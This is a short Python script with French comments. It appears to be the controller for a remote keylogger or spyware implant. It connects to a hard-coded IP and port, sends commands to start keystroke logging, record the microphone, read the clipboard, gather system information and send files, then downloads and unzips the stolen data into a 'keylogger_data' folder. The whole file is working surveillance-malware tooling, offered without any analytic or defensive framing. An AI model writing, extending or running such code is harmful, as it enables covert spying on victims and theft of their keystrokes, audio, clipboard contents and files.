import socket
import zipfile

HOST = "172.16.248.148"
PORT = 8002 

def unzip_files(zip_name, extract_dir):
    with zipfile.ZipFile(zip_name, "r") as archive:
        archive.extractall(extract_dir) 
    print(f"Extraction terminée dans le dossier : {extract_dir}")

def executer_commande(commande):
    client_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    try:
        client_socket.connect((HOST, PORT))
        # 1. Envoi de la commande (ex: "microphone 15" ou "send_files")
        client_socket.sendall(commande.encode('utf-8'))

        # 2. Réception de la réponse initiale
        initial_data = client_socket.recv(2048)
        
        # Cas A : C'est un fichier zip
        if initial_data == b"FILE_COMING":
            print("Téléchargement du fichier zip...")
            with open("send.zip", "wb") as f:
                while True:
                    chunk = client_socket.recv(4096)
                    if not chunk: break
                    f.write(chunk)
            print("Réception terminée.")
            unzip_files("send.zip", "keylogger_data")
            
        # Cas B : C'est une réponse texte simple
        else:
            print(f"Réponse du serveur : {initial_data.decode('utf-8')}")

    except Exception as e:
        print(f"Erreur de connexion : {e}")
    finally:
        client_socket.close()

# --- EXEMPLES D'UTILISATION ---
# executer_commande("computer_information")
# executer_commande("keys start")
# executer_commande("microphone 10")
# executer_commande("send_files") # Déclenchera l'unzip automatiquement

#executer_commande("help")
#executer_commande("clipboard")
executer_commande("send_files")


